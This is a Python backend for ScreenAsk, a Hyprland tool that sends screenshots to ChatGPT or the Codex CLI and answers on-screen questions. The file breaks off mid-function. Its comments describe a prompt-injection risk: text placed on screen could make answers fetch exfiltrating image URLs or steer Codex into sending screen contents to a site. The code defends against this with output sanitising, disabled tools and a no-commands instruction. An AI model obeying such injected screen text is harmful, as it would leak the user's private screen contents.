#!/usr/bin/env python3
"""ScreenAsk for Arch Linux on Hyprland: the backend.

Quickshell (shell.qml) starts this process and draws every window. This process does the rest:
screenshots (grim), ChatGPT (OpenAI API or the Codex CLI), Watch, settings, API keys and the tray icon.
They talk in JSON lines: shell.qml writes commands to stdin, this writes events to stdout.
"""
import io
import json
import os
import re
import shutil
import signal
import stat
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

from PIL import Image, ImageDraw

NAME = "ScreenAsk"
ASK_KEY = "Alt+Shift+Space"
WATCH_KEY = "right Super"
HERE = Path(__file__).resolve().parent
XDG_CONFIG = Path(os.environ.get("XDG_CONFIG_HOME") or Path.home() / ".config")
CONFIG = XDG_CONFIG / "screenask"
# Screenshots go here: the per-user runtime folder, never a shared one like /tmp.
RUNTIME = Path(os.environ.get("XDG_RUNTIME_DIR") or Path.home() / ".cache") / "screenask"
Gio = GLib = None  # loaded in main(), so --selftest runs without PyGObject

MODEL = "gpt-5.5"
INSTRUCTIONS = (
    "The user wants help with a screenshot of their screen. "
    "Answer directly and concisely. Refer to what is visible. Use Markdown sparingly. "
    'If the user asks you to tell or notify them something specific (for example "tell me X in the notification"), '
    "put exactly that text on its own line starting with NOTIFY: at the end of your reply. "
    "Include a NOTIFY: line only when the user asked to be told or notified something."
)
DEFAULT_QUESTION = "What's on my screen? Point out anything notable."


class AppError(Exception):
    pass


class KeyFailure(AppError):
    """The key itself is the problem (revoked, out of quota, rate limited): another key may work."""


class Cancelled(Exception):
    pass


def log(*args):
    print("screenask:", *args, file=sys.stderr, flush=True)


def run(cmd, timeout=10):
    try:
        p = subprocess.run(cmd, capture_output=True, timeout=timeout)
    except FileNotFoundError:
        raise AppError(f"{cmd[0]} is not installed.") from None
    except subprocess.TimeoutExpired:
        raise AppError(f"{cmd[0]} did not answer.") from None
    if p.returncode != 0:
        raise AppError(p.stderr.decode(errors="replace").strip() or f"{cmd[0]} failed.")
    return p.stdout


def private_dir(path):
    """Creates `path` for this user only, and refuses one that is a symlink or someone else's."""
    path.mkdir(parents=True, exist_ok=True, mode=0o700)
    st = os.lstat(path)
    if not stat.S_ISDIR(st.st_mode) or st.st_uid != os.getuid():
        raise SystemExit(f"screenask: {path} is not a folder owned by you; remove it and start again.")
    os.chmod(path, 0o700)


def sanitize(answer):
    """Answers can echo text an attacker put on screen. Images and HTML would make the panel fetch a URL
    that could carry what's on your screen, so every < is escaped (no HTML at all) and images become plain links."""
    answer = answer.replace("<", "&lt;")
    while "![" in answer:  # repeat: "!![" becomes "![" after one pass
        answer = answer.replace("![", "[")
    return answer


def hyprctl(what):
    return json.loads(run(["hyprctl", "-j", what]))


# MARK: settings and keys


def load_json(path, default):
    try:
        value = json.loads(path.read_text())
        return value if isinstance(value, type(default)) else default
    except (OSError, ValueError):
        return default


def save_json(path, value, private=False):
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(".tmp")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    os.fchmod(fd, 0o600 if private else 0o644)  # also when a leftover tmp file had other permissions
    with os.fdopen(fd, "w") as f:
        json.dump(value, f, indent=2)
    os.replace(tmp, path)


DEFAULT_PROMPT = "Help with whatever is on my screen. Be brief."
POSITIONS = ["topLeft", "top", "topRight", "left", "center", "right", "bottomLeft", "bottom", "bottomRight", "system"]
DEFAULTS = {
    "prompt": DEFAULT_PROMPT,  # the standing prompt sent with each screenshot while watching
    "notifyInstruction": "",  # what the model should write in the notification
    "toastPosition": "topRight",  # "system" = the desktop's own notifications
    "toastSeconds": 4.5,
    "useCodex": False,  # codex-p: answer through the Codex CLI's ChatGPT sign-in instead of an API key
    "activeKey": 0,  # the key that worked last, so a key that hit its limit isn't retried first every time
    "onboarded": False,
}
SETTINGS_FILE = CONFIG / "settings.json"
settings = {**DEFAULTS, **load_json(SETTINGS_FILE, {})}


def set_settings(**changes):
    settings.update(changes)
    save_json(SETTINGS_FILE, settings)


# shortcut: keys sit in a file only you can read (like codex's auth.json); move to libsecret if a keyring is a must.
KEYS_FILE = CONFIG / "keys.json"


def keys():
    return [k for k in load_json(KEYS_FILE, []) if isinstance(k, str)]


def set_keys(ks):
    save_json(KEYS_FILE, ks, private=True)


def ready():
    """A key is saved, or answers go through the Codex sign-in, which needs none."""
    return settings["useCodex"] or bool(keys())


def masked(key):
    return "sk-…" + key[-4:]


def compose(base):
    """Merges the notification instruction onto a prompt so the model emits a matching NOTIFY: line."""
    note = settings["notifyInstruction"].strip()
    if not note:
        return base
    return (base + "\n\nEnd your reply with one line that starts with NOTIFY: and gives what this instruction asks for. "
            "Never repeat the instruction itself.\nInstruction: " + note)


def plain(s):
    return "".join(c for c in s.lower() if c.isalnum())


def split(answer):
    """Splits off a model-emitted NOTIFY: line. Returns the answer without it, and the notification text or None."""
    note, kept = None, []
    for line in answer.split("\n"):
        t = line.strip()
        if t[:7].upper() == "NOTIFY:":
            note = t[7:].strip()
        else:
            kept.append(line)
    # A model that copies the instruction back has given no answer: don't show the instruction as one.
    if note is not None and (not plain(note) or plain(note) == plain(settings["notifyInstruction"])):
        note = None
    return "\n".join(kept).strip(), note


# MARK: OpenAI


def error_message(data):
    try:
        return json.loads(data)["error"]["message"]
    except (ValueError, KeyError, TypeError):
        return None


def parse(line):
    """One server-sent-event line from the Responses API stream: ("id", x), ("text", t) or None."""
    if not line.startswith("data: "):
        return None
    try:
        obj = json.loads(line[6:])
    except ValueError:
        return None
    response = obj.get("response") or {}
    kind = obj.get("type")
    if kind == "response.created" and response.get("id"):
        return ("id", response["id"])
    if kind == "response.output_text.delta" and isinstance(obj.get("delta"), str):
        return ("text", obj["delta"])
    if kind == "error":
        raise AppError(obj.get("message") or (obj.get("error") or {}).get("message") or "OpenAI error")
    if kind == "response.failed":
        raise AppError((response.get("error") or {}).get("message") or "The request failed.")
    return None


def openai_request(url, key, body=None):
    req = urllib.request.Request(url, data=body and json.dumps(body).encode(),
                                 headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        return urllib.request.urlopen(req, timeout=90)
    except urllib.error.HTTPError as e:
        message = error_message(e.read()) or f"OpenAI returned HTTP {e.code}."
        if e.code == 401 and body is None:
            raise AppError("OpenAI rejected that key. Copy it again and paste the whole thing.") from None
        if e.code == 404 and body is None:
            raise AppError(f"This key can't use {MODEL} yet. Add billing at platform.openai.com, then try again.") from None
        raise (KeyFailure if e.code in (401, 403, 429) else AppError)(message) from None
    except urllib.error.URLError:
        raise AppError("Couldn't reach OpenAI. Check your internet connection.") from None


def check_key(key):
    """Confirms the key works and can use the model before it is saved."""
    openai_request(f"https://api.openai.com/v1/models/{MODEL}", key).close()


def openai_ask(question, image, previous_id, key):
    """Streams one answer with one key. Follow-ups pass previous_id and no image: OpenAI keeps the context."""
    import base64
    content = [{"type": "input_text", "text": question}]
    if image:
        content.append({"type": "input_image", "image_url": "data:image/jpeg;base64," + base64.b64encode(image).decode()})
    body = {"model": MODEL, "stream": True, "instructions": INSTRUCTIONS, "input": [{"role": "user", "content": content}]}
    if previous_id:
        body["previous_response_id"] = previous_id
    with openai_request("https://api.openai.com/v1/responses", key, body) as resp:
        for raw in resp:
            event = parse(raw.decode(errors="replace").rstrip("\r\n"))
            if event:
                yield event


# MARK: Codex (codex-p)

CODEX_INSTRUCTIONS = INSTRUCTIONS + " Answer only from the attached screenshot. Do not run commands, read files or edit anything."
# Speed: low reasoning, the fast tier, and none of Codex's agent tools (a screenshot question needs none).
# No web search either: text on screen could steer it into sending what it sees to a site.
CODEX_FAST = ["-c", 'model_reasoning_effort="low"', "-c", 'service_tier="fast"', "-c", 'web_search="disabled"'] + [
    a for f in ["plugins", "apps", "multi_agent", "shell_tool", "unified_exec", "skill_search", "browser_use",
                "computer_use", "image_generation", "hooks", "goals", "shell_snapshot", "tool_suggest", "view_image",
                "in_app_browser", "skill_mcp_dependency_install"] for a in ("--disable", f)]


def codex_parse(line):
    """One JSONL line from `codex exec --json`: (event, error). Errors are returned, not raised:
    Codex also reports retries this way, so only a run that ends without an answer fails."""
    try:
        obj = json.loads(line)
    except ValueError:
        return None, None  # login-shell noise
    if not isinstance(obj, dict):
        return None, None
    item = obj.get("item") or {}
    kind = obj.get("type")
    if kind == "thread.started" and obj.get("thread_id"):
        return ("id", obj["thread_id"]), None
    if kind == "item.completed" and item.get("type") == "agent_message" and isinstance(item.get("text"), str):
        return ("text", item["text"]), None
    if kind == "error":
        return None, obj.get("message") or "Codex error"
    if kind == "turn.failed":
        return None, (obj.get("error") or {}).get("message") or "Codex failed."
    return None, None


def codex_command(args):
    if shutil.which("codex"):
        return ["codex", *args]
    # Not on the session's PATH: a login shell finds it where npm or nvm put it.
    shell = os.environ.get("SHELL", "/bin/bash")
    shell = shell if Path(shell).name in ("bash", "zsh") else "/bin/bash"
    return [shell, "-lc", 'exec codex "$@"', "codex", *args]


def kill_group(p):
    """Kills a process started with start_new_session and everything it spawned, so no child keeps its pipes open."""
    try:
        os.killpg(p.pid, signal.SIGKILL)
    except (ProcessLookupError, PermissionError):
        pass


def codex_ask(question, image, thread_id, keep, timeout=90):
    """Runs one Codex turn. keep=False (Watch) leaves no session on disk. A follow-up resumes the thread.
    A turn that takes longer than `timeout` seconds is killed, so a hung Codex can't block forever."""
    folder = RUNTIME / "codex"
    private_dir(folder)
    name = f"{os.getpid()}-{time.monotonic_ns()}"
    shot, errlog = folder / f"{name}.jpg", folder / f"{name}.log"
    args = ["exec"] + (["resume"] if thread_id else [])
    args += ["--json", "--skip-git-repo-check", "--ignore-user-config", "--ignore-rules", *CODEX_FAST]
    if not keep:
        args.append("--ephemeral")
    if thread_id:
        args += [thread_id, "-"]
    else:
        shot.write_bytes(image)
        args += ["-s", "read-only", "-C", str(folder), "-i", str(shot), "-"]  # "-": prompt on stdin
    p = deadline = None
    try:
        with open(errlog, "wb") as err:
            p = subprocess.Popen(codex_command(args), stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=err,
                                 start_new_session=True)
        deadline = threading.Timer(timeout, kill_group, (p,))
        deadline.daemon = True
        deadline.start()
        p.stdin.write((question if thread_id else CODEX_INSTRUCTIONS + "\n\n" + question).encode())
        p.stdin.close()
        answered, last_error = False, None
        for raw in p.stdout:
            event, error = codex_parse(raw.decode(errors="replace"))
            last_error = error or last_error
            if not event or event == ("text", ""):
                continue
            if event[0] == "text":
                yield ("text", "\n\n" + event[1] if answered else event[1])
                answered = True
            else:
                yield event
        p.wait()
        if p.returncode == -signal.SIGKILL:
            raise AppError(f"Codex didn't answer within {timeout} seconds.")
        if p.returncode == 127:
            raise AppError("Codex CLI not found. Install it (npm i -g @openai/codex), then run codex login in a terminal.")
        if not answered or p.returncode != 0:
            lines = [l for l in errlog.read_text(errors="replace").splitlines() if "rmcp" not in l and not l.startswith("Reading prompt")]
            raise AppError(last_error or (lines[-1] if lines else f"Codex exited with status {p.returncode}. Run codex login in a terminal."))
    finally:  # also when the caller stops reading (Watch turned off, panel closed)
        if deadline:
            deadline.cancel()
        if p and p.poll() is None:
            kill_group(p)
            p.wait()
        shot.unlink(missing_ok=True)
        errlog.unlink(missing_ok=True)


def send(question, image, previous_id, on_text, follow_ups=True):
    """Asks with the active key; if that key is out of quota, rate limited or revoked, moves on to the next.
    Returns the response id for follow-ups."""
    if settings["useCodex"]:
        rid = None
        for kind, value in codex_ask(question, image, previous_id, follow_ups):
            if kind == "id":
                rid = value
            else:
                on_text(value)
        return rid
    ks = keys()
    if not ks:
        raise AppError("No API key saved. Open Setup from the tray icon.")
    failure = AppError("No key worked.")
    for attempt in range(len(ks)):
        index = (settings["activeKey"] + attempt) % len(ks)
        # Another key may belong to another project that can't see the earlier conversation: resend the screenshot.
        previous = previous_id if attempt == 0 else None
        try:
            rid = None
            for kind, value in openai_ask(question, None if previous else image, previous, ks[index]):
                if kind == "id":
                    rid = value
                else:
                    on_text(value)
            if index != settings["activeKey"]:
                set_settings(activeKey=index)
            return rid
        except KeyFailure as e:
            log(f"key {masked(ks[index])} failed, trying next: {e}")
            failure = e
    if len(ks) == 1:
        raise failure
    raise AppError(f"All {len(ks)} API keys failed. Last error: {failure}")


# MARK: screen

GRID_W, GRID_H = 64, 40


class Shot:
    def __init__(self, image, jpeg):
        self.image, self.jpeg = image, jpeg


def own_boxes(layers, monitor, scale, size):
    """Pixel boxes of ScreenAsk's own windows on `monitor`, from `hyprctl -j layers` (global, logical coordinates)."""
    boxes = []
    for level in (layers.get(monitor["name"]) or {}).get("levels", {}).values():
        for layer in level:
            if not str(layer.get("namespace", "")).startswith("screenask"):
                continue
            x, y = (layer["x"] - monitor["x"]) * scale, (layer["y"] - monitor["y"]) * scale
            box = (max(0, int(x) - 2), max(0, int(y) - 2),
                   min(size[0], int(x + layer["w"] * scale) + 3), min(size[1], int(y + layer["h"] * scale) + 3))
            if box[0] < box[2] and box[1] < box[3]:
                boxes.append(box)
    return boxes


def paint_over(image, previous, boxes):
    """Covers each box with what was there in the previous frame (black if none), so ScreenAsk never sees itself."""
    for box in boxes:
        patch = (previous.crop(box) if previous is not None and previous.size == image.size
                 else Image.new("RGB", (box[2] - box[0], box[3] - box[1])))
        image.paste(patch, box[:2])


class Screen:
    """Captures the focused monitor. Popups, the ask panel and settings are layers, which grim captures too:
    their spots are painted over with the last frame, so Watch doesn't answer, or react to, its own popups."""

    def __init__(self):
        self.lock = threading.Lock()
        self.previous = None

    def capture(self):
        with self.lock:
            monitors = hyprctl("monitors")
            if not monitors:
                raise AppError("No display found.")
            m = next((m for m in monitors if m.get("focused")), monitors[0])
            raw = run(["grim", "-o", m["name"], "-t", "ppm", "-"])
            image = Image.open(io.BytesIO(raw)).convert("RGB")
            scale = m.get("scale") or 1
            try:  # after grim: a window there during the capture is still there now
                paint_over(image, self.previous, own_boxes(hyprctl("layers"), m, scale, image.size))
            except (AppError, KeyError, TypeError, ValueError) as e:
                log("couldn't hide own windows:", e)
            self.previous = image.copy()
            # Logical size, not HiDPI pixels: text stays readable and the upload is smaller, so answers come faster.
            if scale != 1:
                image = image.resize((round(image.width / scale), round(image.height / scale)), Image.LANCZOS)
            buf = io.BytesIO()
            image.save(buf, "JPEG", quality=80)
            return Shot(image, buf.getvalue())


def fingerprint(image):
    """A 64×40 grayscale thumbnail, cheap to compare between screenshots."""
    return image.convert("L").resize((GRID_W, GRID_H), Image.BILINEAR).tobytes()


def differs(a, b):
    """True when enough of the screen changed to be worth a new answer.
    Skips the top 2 rows (the bar's clock) and ignores small flickers."""
    if b is None or len(a) != len(b):
        return True
    return sum(1 for x, y in zip(a[GRID_W * 2:], b[GRID_W * 2:]) if abs(x - y) > 10) >= 3


# MARK: watch


def rule(done):
    return ("\n\nSeveral questions may be on screen. Work on exactly one: reading from the top of the screen down, "
            "the first question that is not in the already-answered list below.\n"
            "Already answered (possibly written without their numbers):"
            + ("\n(none yet)" if not done else "".join("\n- " + d for d in done))
            + "\n\nReply in exactly this format, three lines:\n"
            "QUESTION: <that question, copied word for word from the screen>\n"
            "<your answer to that question only>\n"
            "NOTIFY: <the notification text for that question only>\n"
            "If every question on screen is in the already-answered list, reply with only this line: QUESTION: DONE\n"
            "If there is no question on screen at all, reply with only this line: QUESTION: NONE")


def key(text):
    """Same question despite case, spacing, punctuation or a leading number ("1.", "Q2)", "Question 3:")."""
    return plain(re.sub(r"^\s*(question|q)?\s*\d+\s*[.):\-]\s*", "", text.lower()))


def question(reply):
    """Splits off the QUESTION: line. Returns (rest, q): q is ("some", text), ("none",), ("done",) or ("missing",)."""
    q, kept = ("missing",), []
    for line in reply.split("\n"):
        t = line.strip()
        if t[:9].upper() != "QUESTION:":
            kept.append(line)
            continue
        text = t[9:].strip()
        q = {"done": ("done",), "none": ("none",), "": ("none",)}.get(key(text), ("some", text))
    return "\n".join(kept), q


class Watch:
    """Headless. While on, checks the screen every 0.7 seconds. Once it has changed and settled (a scroll or new page
    has stopped moving), it answers the questions on it one at a time, top to bottom: each request names the questions
    already answered and asks for the first one that isn't, until none are left. Each answer is its own notification."""
    TICK = 0.7
    MAX_PER_SCREEN = 15  # stops a confused model from looping on one screen

    def __init__(self, app):
        self.app = app
        self.stopped = False
        self.wake = threading.Event()
        self.answered = []  # (text, key), this session, oldest first
        self.last_sent = None  # screen the last answer is about
        self.last_seen = None  # screen at the previous tick
        self.error_shown = False  # don't repeat the same error every tick

    def start(self):
        threading.Thread(target=self.loop, daemon=True).start()

    def stop(self):
        self.stopped = True
        self.wake.set()

    def loop(self):
        while not self.stopped:
            try:
                self.check()
            except Exception as e:  # never let one bad tick end Watch
                self.report_error(str(e))
            self.wake.wait(self.TICK)

    def check(self):
        shot = self.capture()
        if not shot:
            return
        snap = fingerprint(shot.image)
        try:
            # Changed since the last answer, and the same as one tick ago (not mid-scroll or mid-typing).
            if not differs(snap, self.last_sent) or (self.last_sent is not None and differs(snap, self.last_seen)):
                return
            repeats = 0
            for _ in range(self.MAX_PER_SCREEN):
                self.last_sent = snap
                reply = self.fetch(shot.jpeg)
                if reply is None or self.stopped:
                    return
                rest, q = question(reply)
                if q[0] in ("done", "none"):  # none: no question on screen, nothing to say
                    return
                if q[0] == "missing":  # ignored the format, so it can't be checked against what's answered: ask again
                    repeats += 1
                    if repeats == 2:
                        return
                elif any(k == key(q[1]) for _, k in self.answered):
                    repeats += 1  # model picked an answered one: ask once more, then give up on this screen
                    if repeats == 2:
                        return
                else:
                    repeats = 0
                    self.answered.append((q[1], key(q[1])))
                    self.notify(rest)
                # Move down: look again (the screen may have scrolled meanwhile) for the next unanswered question.
                shot = self.capture()
                if not shot:
                    return
                snap = fingerprint(shot.image)
        finally:
            self.last_seen = snap

    def capture(self):
        try:
            return self.app.screen.capture()
        except AppError as e:
            self.report_error(f"Couldn't take a screenshot: {e}")
            return None

    def fetch(self, jpeg):
        parts = []

        def on_text(t):
            if self.stopped:
                raise Cancelled
            parts.append(t)

        try:
            send(compose(settings["prompt"]) + rule([t for t, _ in self.answered[-30:]]), jpeg, None, on_text, follow_ups=False)
            self.error_shown = False
            return "".join(parts)
        except Cancelled:
            return None
        except Exception as e:
            if not self.stopped:
                self.report_error(str(e))
            return None

    def notify(self, reply):
        shown, note = split(reply)
        text = note or shown
        if text:  # nothing to say: no notification
            self.post(text)

    def post(self, text):
        with self.app.post_lock:  # turning Watch off clears popups under the same lock, so none slips in after
            if not self.stopped:
                self.app.post(text)

    def report_error(self, message):
        log("watch:", message)
        if self.stopped or self.error_shown:  # one notification, not one per tick
            return
        self.error_shown = True
        self.post(f"Watch stopped responding: {message}")


# MARK: tray

SNI_XML = """<node><interface name="org.kde.StatusNotifierItem">
<property name="Category" type="s" access="read"/><property name="Id" type="s" access="read"/>
<property name="Title" type="s" access="read"/><property name="Status" type="s" access="read"/>
<property name="IconName" type="s" access="read"/><property name="IconPixmap" type="a(iiay)" access="read"/>
<property name="ToolTip" type="(sa(iiay)ss)" access="read"/><property name="ItemIsMenu" type="b" access="read"/>
<property name="Menu" type="o" access="read"/>
<method name="Activate"><arg type="i" direction="in"/><arg type="i" direction="in"/></method>
<method name="SecondaryActivate"><arg type="i" direction="in"/><arg type="i" direction="in"/></method>
<method name="ContextMenu"><arg type="i" direction="in"/><arg type="i" direction="in"/></method>
<method name="Scroll"><arg type="i" direction="in"/><arg type="s" direction="in"/></method>
<signal name="NewIcon"/><signal name="NewTitle"/><signal name="NewToolTip"/><signal name="NewStatus"><arg type="s"/></signal>
</interface></node>"""

MENU_XML = """<node><interface name="com.canonical.dbusmenu">
<method name="GetLayout"><arg type="i" direction="in"/><arg type="i" direction="in"/><arg type="as" direction="in"/>
<arg type="u" direction="out"/><arg type="(ia{sv}av)" direction="out"/></method>
<method name="GetGroupProperties"><arg type="ai" direction="in"/><arg type="as" direction="in"/><arg type="a(ia{sv})" direction="out"/></method>
<method name="GetProperty"><arg type="i" direction="in"/><arg type="s" direction="in"/><arg type="v" direction="out"/></method>
<method name="Event"><arg type="i" direction="in"/><arg type="s" direction="in"/><arg type="v" direction="in"/><arg type="u" direction="in"/></method>
<method name="EventGroup"><arg type="a(isvu)" direction="in"/><arg type="ai" direction="out"/></method>
<method name="AboutToShow"><arg type="i" direction="in"/><arg type="b" direction="out"/></method>
<method name="AboutToShowGroup"><arg type="ai" direction="in"/><arg type="ai" direction="out"/><arg type="ai" direction="out"/></method>
<signal name="LayoutUpdated"><arg type="u"/><arg type="i"/></signal>
<signal name="ItemsPropertiesUpdated"><arg type="a(ia{sv})"/><arg type="a(ias)"/></signal>
<property name="Version" type="u" access="read"/><property name="TextDirection" type="s" access="read"/>
<property name="Status" type="s" access="read"/><property name="IconThemePath" type="as" access="read"/>
</interface></node>"""


def eye_pixmap(size, watching):
    """The eye icon as ARGB32 bytes (the tray protocol's format): outlined, or filled red while watching."""
    s = size * 4  # drawn large, then scaled down for smooth edges
    img = Image.new("RGBA", (s, s), (0, 0, 0, 0))
    d = ImageDraw.Draw(img)
    color = (235, 64, 52, 255) if watching else (230, 230, 230, 255)
    d.ellipse((s * 0.06, s * 0.24, s * 0.94, s * 0.76), outline=color, fill=color if watching else None, width=round(s * 0.08))
    d.ellipse((s * 0.36, s * 0.36, s * 0.64, s * 0.64), fill=(255, 255, 255, 255) if watching else color)
    r, g, b, a = img.resize((size, size), Image.LANCZOS).split()
    return Image.merge("RGBA", (a, r, g, b)).tobytes()


class Tray:
    """The eye in the bar's tray (StatusNotifierItem), with its menu (dbusmenu). Runs on the GLib main loop."""

    def __init__(self, app):
        self.app = app
        self.revision = 1
        self.bus = Gio.bus_get_sync(Gio.BusType.SESSION)
        self.name = f"org.kde.StatusNotifierItem-{os.getpid()}-1"
        sni = Gio.DBusNodeInfo.new_for_xml(SNI_XML).interfaces[0]
        menu = Gio.DBusNodeInfo.new_for_xml(MENU_XML).interfaces[0]
        self.bus.register_object("/StatusNotifierItem", sni, self.on_call, self.on_get, None)
        self.bus.register_object("/MenuBar", menu, self.on_call, self.on_get, None)
        Gio.bus_own_name_on_connection(self.bus, self.name, Gio.BusNameOwnerFlags.NONE, None, None)
        # The bar may start after ScreenAsk, or restart: register each time a tray host appears.
        Gio.bus_watch_name_on_connection(self.bus, "org.kde.StatusNotifierWatcher", Gio.BusNameWatcherFlags.NONE,
                                         self.on_watcher, None)

    def on_watcher(self, bus, name, owner):
        bus.call("org.kde.StatusNotifierWatcher", "/StatusNotifierWatcher", "org.kde.StatusNotifierWatcher",
                 "RegisterStatusNotifierItem", GLib.Variant("(s)", (self.name,)), None, Gio.DBusCallFlags.NONE, -1, None, None)

    def items(self):
        watching = self.app.watch is not None
        return [
            (1, f"Ask About My Screen  ({ASK_KEY})"),
            (2, f"{'Stop' if watching else 'Start'} Watching  ({WATCH_KEY})"),
            (3, "Test Notification"),
            (100, None),
            (4, "Settings…"),
            (5, "API Keys…"),
            (6, "Use Codex Sign-In (codex-p)"),
            (7, "Setup…"),
            (101, None),
            (8, f"Quit {NAME}"),
        ]

    def props(self, item_id, label):
        if label is None:
            return {"type": GLib.Variant("s", "separator")}
        p = {"label": GLib.Variant("s", label), "enabled": GLib.Variant("b", True), "visible": GLib.Variant("b", True)}
        if item_id == 6:
            p["toggle-type"] = GLib.Variant("s", "checkmark")
            p["toggle-state"] = GLib.Variant("i", 1 if settings["useCodex"] else 0)
        return p

    def layout(self):
        children = [GLib.Variant("(ia{sv}av)", (i, self.props(i, l), [])) for i, l in self.items()]
        return (0, {"children-display": GLib.Variant("s", "submenu")}, children)

    def on_get(self, bus, sender, path, iface, prop):
        values = {
            "Category": GLib.Variant("s", "ApplicationStatus"),
            "Id": GLib.Variant("s", "screenask"),
            "Title": GLib.Variant("s", NAME),
            "Status": GLib.Variant("s", "Active"),
            "IconName": GLib.Variant("s", ""),
            "IconPixmap": GLib.Variant("a(iiay)", [(n, n, eye_pixmap(n, self.app.watch is not None)) for n in (22, 44)]),
            "ToolTip": GLib.Variant("(sa(iiay)ss)", ("", [], NAME, "Watching your screen" if self.app.watch else "")),
            "ItemIsMenu": GLib.Variant("b", True),  # clicking the eye opens the menu, like the Mac menu bar
            "Menu": GLib.Variant("o", "/MenuBar"),
            "Version": GLib.Variant("u", 3),
            "TextDirection": GLib.Variant("s", "ltr"),
            "IconThemePath": GLib.Variant("as", []),
        }
        if iface == "com.canonical.dbusmenu" and prop == "Status":
            return GLib.Variant("s", "normal")
        return values.get(prop)

    def on_call(self, bus, sender, path, iface, method, params, invocation):
        args = params.unpack()
        if method in ("Activate", "SecondaryActivate"):  # hosts that don't open the menu themselves
            GLib.idle_add(self.app.ask)
            reply = None
        elif method in ("ContextMenu", "Scroll"):
            reply = None
        elif method == "GetLayout":
            reply = GLib.Variant("(u(ia{sv}av))", (self.revision, self.layout()))
        elif method == "GetGroupProperties":
            ids = args[0]
            reply = GLib.Variant("(a(ia{sv}))", ([(i, self.props(i, l)) for i, l in self.items() if not ids or i in ids],))
        elif method == "GetProperty":
            props = dict((i, self.props(i, l)) for i, l in self.items()).get(args[0], {})
            reply = GLib.Variant("(v)", (props.get(args[1], GLib.Variant("s", "")),))
        elif method == "Event":
            if args[1] == "clicked":
                GLib.idle_add(self.app.menu_action, args[0])
            reply = None
        elif method == "EventGroup":
            for item_id, event, _, _ in args[0]:
                if event == "clicked":
                    GLib.idle_add(self.app.menu_action, item_id)
            reply = GLib.Variant("(ai)", ([],))
        elif method == "AboutToShow":
            reply = GLib.Variant("(b)", (False,))
        elif method == "AboutToShowGroup":
            reply = GLib.Variant("(aiai)", ([], []))
        else:
            invocation.return_dbus_error("org.freedesktop.DBus.Error.UnknownMethod", method)
            return
        invocation.return_value(reply)

    def update(self):
        """The eye's color and the menu's labels follow Watch and codex-p."""
        self.revision += 1
        self.bus.emit_signal(None, "/StatusNotifierItem", "org.kde.StatusNotifierItem", "NewIcon", None)
        self.bus.emit_signal(None, "/StatusNotifierItem", "org.kde.StatusNotifierItem", "NewToolTip", None)
        self.bus.emit_signal(None, "/MenuBar", "com.canonical.dbusmenu", "LayoutUpdated", GLib.Variant("(ui)", (self.revision, 0)))


# MARK: app


def hyprland_lines():
    """Config lines for the hotkeys and autostart, in the syntax of the config this machine uses."""
    ipc = "qs -c screenask ipc call screenask"
    if (XDG_CONFIG / "hypr" / "hyprland.lua").exists():
        return "~/.config/hypr/hyprland.lua", "\n".join([
            f'hl.bind("ALT + SHIFT + space", hl.dsp.exec_cmd("{ipc} ask"))',
            f'hl.bind("Super_R", hl.dsp.exec_cmd("{ipc} toggleWatch"), {{ release = true }})',
            'hl.layer_rule({ match = { namespace = "^screenask" }, no_anim = true })',
            'hl.on("hyprland.start", function() hl.exec_cmd("qs -c screenask") end)',
        ])
    return "~/.config/hypr/hyprland.conf", "\n".join([
        f"bind = ALT SHIFT, space, exec, {ipc} ask",
        f"bindr = SUPER, Super_R, exec, {ipc} toggleWatch",
        "layerrule = noanim, ^(screenask)",
        "exec-once = qs -c screenask",
    ])


class App:
    def __init__(self):
        self.out_lock = threading.Lock()
        self.post_lock = threading.Lock()
        self.screen = Screen()
        self.watch = None
        self.tray = None
        self.ask_gen = 0  # bumped by each new screenshot and by closing the panel: older answers are dropped
        self.ask_image = None
        self.ask_id = None
        self.note_ids = []  # desktop notifications this session, so they can be cleared

    def emit(self, **event):
        with self.out_lock:
            try:
                sys.stdout.write(json.dumps(event) + "\n")
                sys.stdout.flush()
            except BrokenPipeError:
                os._exit(0)  # Quickshell is gone

    def start(self):
        try:
            self.tray = Tray(self)
        except Exception as e:  # no session bus: everything still works from the hotkeys
            log("tray unavailable:", e)
        if not settings["onboarded"] or not ready():
            self.open_setup()

    def dispatch(self, msg):
        try:
            t = msg.get("t")
            if t == "ask":
                self.ask()
            elif t == "askSend":
                self.ask_send(str(msg.get("q", "")))
            elif t == "askClose":
                self.ask_gen += 1
                self.remove_shots()
            elif t == "toggleWatch":
                self.toggle_watch()
            elif t == "toastShown":
                self.play_sound()
            elif t == "openSettings":
                self.open_settings()
            elif t == "saveSettings":
                self.save_settings(msg.get("settings") or {})
            elif t == "openSetup":
                self.open_setup(msg.get("step"))
            elif t == "addKey":
                self.add_key(str(msg.get("key", "")))
            elif t == "removeKey":
                self.remove_key(msg.get("index"))
            elif t == "setCodex":
                set_settings(useCodex=bool(msg.get("on")))
                self.update_tray()
            elif t == "finishSetup":
                set_settings(onboarded=True)
                if msg.get("tryNow"):
                    self.ask(delay=0.4)
            elif t == "quit":
                self.emit(t="quit")
        except Exception as e:
            log("command failed:", msg, repr(e))
        return False  # GLib.idle_add: run once

    def menu_action(self, item_id):
        actions = {1: lambda: self.ask(delay=0.3), 2: self.toggle_watch, 3: lambda: self.post("Test notification — notifications are working."),
                   4: self.open_settings, 5: lambda: self.open_setup(1), 6: self.toggle_codex, 7: self.open_setup,
                   8: lambda: self.emit(t="quit")}
        if item_id in actions:
            actions[item_id]()
        return False

    def update_tray(self):
        if self.tray:
            GLib.idle_add(lambda: self.tray.update() and False)

    # notifications

    def post(self, text):
        text = text.strip()
        if not text:
            return
        if settings["toastPosition"] != "system":
            self.emit(t="toast", text=text, position=settings["toastPosition"], seconds=settings["toastSeconds"])
            return
        try:
            bus = Gio.bus_get_sync(Gio.BusType.SESSION)
            result = bus.call_sync("org.freedesktop.Notifications", "/org/freedesktop/Notifications",
                                   "org.freedesktop.Notifications", "Notify",
                                   GLib.Variant("(susssasa{sv}i)", (NAME, 0, str(HERE / "icon.svg"), NAME, text, [], {}, -1)),
                                   GLib.VariantType("(u)"), Gio.DBusCallFlags.NONE, -1, None)
            self.note_ids.append(result.unpack()[0])
        except Exception as e:
            log("notify failed:", e)

    def clear_notifications(self):
        """Takes down everything ScreenAsk has on screen or queued, in both notification styles."""
        self.emit(t="clearToasts")
